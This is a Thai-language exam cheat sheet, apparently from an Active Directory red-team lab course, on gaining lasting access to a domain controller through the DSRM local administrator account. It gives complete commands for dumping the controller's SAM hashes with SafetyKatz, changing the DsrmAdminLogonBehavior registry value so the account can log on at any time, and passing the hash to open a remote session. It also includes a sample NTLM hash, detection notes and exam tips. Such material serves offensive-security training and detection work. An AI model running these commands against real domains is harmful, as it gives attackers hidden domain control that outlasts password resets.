## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Domain Persistence** — หลังได้ DA แล้ว ขโมย local admin hash ของ DC ไว้เป็นกุญแจสำรองเข้า DC ตลอดกาล

---

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- สิทธิ์ที่ต้องมี: **Domain Admin**
- เครื่องมือที่ต้องมี: **SafetyKatz.exe**
- ข้อมูลที่ต้องรู้ล่วงหน้า:
    - IP ของ DC (ใช้ IP แทนชื่อเครื่อง เพราะเป็น local account)
    - NTLM hash ของ DSRM Administrator (ได้จาก lsadump::sam)

---

## ⚔️ คำสั่งโจมตี (Attack Command)

วิธีที่ 1: **ดึง DSRM hash ออกจาก DC**

```powershell
# dump local SAM ของ DC → จะเห็น hash ของ DSRM Administrator
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "token::elevate" "lsadump::sam"

# เปรียบเทียบกับ domain account เพื่อแยกว่าอันไหนคือ DSRM
SafetyKatz.exe "lsadump::lsa /patch"
# → hash แรกที่ต่างออกไป = DSRM local Administrator
```

วิธีที่ 2: **แก้ Registry + เข้า DC ด้วย DSRM hash**

```powershell
# Step 1: เปิดให้ DSRM login ได้ตอน DC ทำงานปกติ (ปกติทำได้แค่ Safe Mode)
winrs -r:dcorp-dc cmd
reg add "HKLM\System\CurrentControlSet\Control\Lsa" `
/v "DsrmAdminLogonBehavior" /t REG_DWORD /d 2 /f

# Step 2: Pass-the-Hash เข้า DC ด้วย DSRM hash
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "sekurlsa::evasive-pth /domain:dcorp-dc /user:Administrator /ntlm:a102ad5753f4c441e3af31c97fad86fd /run:cmd.exe" "exit"

# Step 3: เชื่อมต่อผ่าน IP (ห้ามใช้ชื่อ domain เด็ดขาด)
Set-Item WSMan:\localhost\Client\TrustedHosts 172.16.2.1
Enter-PSSession -ComputerName 172.16.2.1 `
-Authentication NegotiateWithImplicitCredential
```

> Registry key ทำหน้าที่อะไร?

```
DsrmAdminLogonBehavior คือ "กฎ" ว่า
DSRM account จะ login ได้ตอนไหน

/d
ค่า 0 = login ได้แค่ตอน Safe Mode เท่านั้น  (default)
ค่า 1 = login ได้ตอน Safe Mode + DC หยุด AD Services
ค่า 2 = login ได้ตลอดเวลา ไม่ว่า DC จะอยู่สถานะไหน ← เราต้องการอันนี้
```

---

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- เข้า DC ได้โดยตรงผ่าน local account
- ไม่ขึ้นกับ domain account ใดๆ ทั้งสิ้น
- แม้ Blue Team เปลี่ยน password ทุก domain account → ยังเข้าได้อยู่

---

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- รัน **DCSync** ดึง hash ทุก account ในโดเมนใหม่อีกรอบ
- วาง **Persistence ชั้นอื่น** เพิ่มเติม เช่น AdminSDHolder, DCSync Rights เผื่อ DSRM ถูกเปลี่ยน

---

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- Registry key `DsrmAdminLogonBehavior = 2` บน DC คือ red flag ชัดมาก
- Event **4657** — Registry value ถูกแก้ไข
- Event **4624 Logon Type 3** จาก IP แปลกที่ login เข้า DC ด้วย local account

---

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- ต้องใช้ **IP แทนชื่อเครื่อง** เสมอ เพราะ DSRM เป็น local account ไม่มีใน Kerberos/DNS
- **Registry key สำคัญพอๆ กับ hash** — ถ้าไม่แก้ค่าเป็น 2 ก็เข้าไม่ได้แม้มี hash
- DSRM password เปลี่ยนได้แค่ผ่าน `ntdsutil` เท่านั้น ไม่ใช่ผ่าน AD ปกติ
- ควรใช้คู่กับ persistence ชั้นอื่น เพราะถ้า DSRM ถูกเปลี่ยนแล้วไม่มีทางกลับมา dump hash ใหม่ได้ → หมดสิทธิ์ทันที